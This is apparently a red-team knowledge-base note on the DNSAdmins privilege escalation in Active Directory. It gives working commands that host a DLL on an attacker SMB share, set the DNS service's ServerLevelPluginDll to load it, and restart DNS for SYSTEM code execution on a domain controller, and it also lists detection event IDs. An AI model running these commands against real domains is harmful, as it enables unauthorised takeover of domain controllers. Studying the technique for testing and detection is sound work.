---
note_id: AD-4A-02
title: "DNSAdmins service control"
type: technique
phase: privesc
impact_tier: standard
state_modifying: true
tools: [bloodhound, powerview]
canvas_node_id: 396fcb53358f
tags: [active-directory, technique, phase/privesc, state-modifying]
---

# DNSAdmins service control

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**Phase:** `privesc`  |  **Tools:** `bloodhound`, `powerview`
> **Detection:** Monitor DNSAdmins membership, DNS Server service configuration, module/image loads and service restarts on domain controllers.

---

### Affected object / attribute
**DNS service registry `ServerLevelPluginDll`** on a DC.

### Concept (deep)
`DNSAdmins` can set **`ServerLevelPluginDll`** via RPC. The DNS service runs as **SYSTEM on a DC** and loads the DLL on restart → **SYSTEM code execution on the DC**.

### Attack flow (Mermaid)
```mermaid
flowchart TD
    A[DNSAdmins member] --> B[dnscmd /config /serverlevelplugindll]
    B --> C[Restart DNS service]
    C --> D[SYSTEM loads attacker DLL]
    D --> E[Code execution on DC]
```

### Commands
```bash
# ── Host the DLL ─────────────────────────────────────────────────────
impacket-smbserver share ./dll -smb2support

# ── Point DNS at the DLL ─────────────────────────────────────────────
dnscmd DC01 /config /serverlevelplugindll \\10.10.10.99\share\evil.dll

# ── Restart DNS ──────────────────────────────────────────────────────
sc \\DC01 stop dns
sc \\DC01 start dns
```

### Detection
DNS registry **`ServerLevelPluginDll`** (**4657**); DNS service restart (**7036**); `dns.exe` loading a non-Microsoft DLL (**Sysmon 7**).

---

## Connections
- **Parent MOC:** [[04a - ACL, GPO, DNS & Sites Abuse]]
- **Tools Used:** [[BloodHound]], [[PowerSploit]]
- **Visual Map:** [[AD.canvas]]
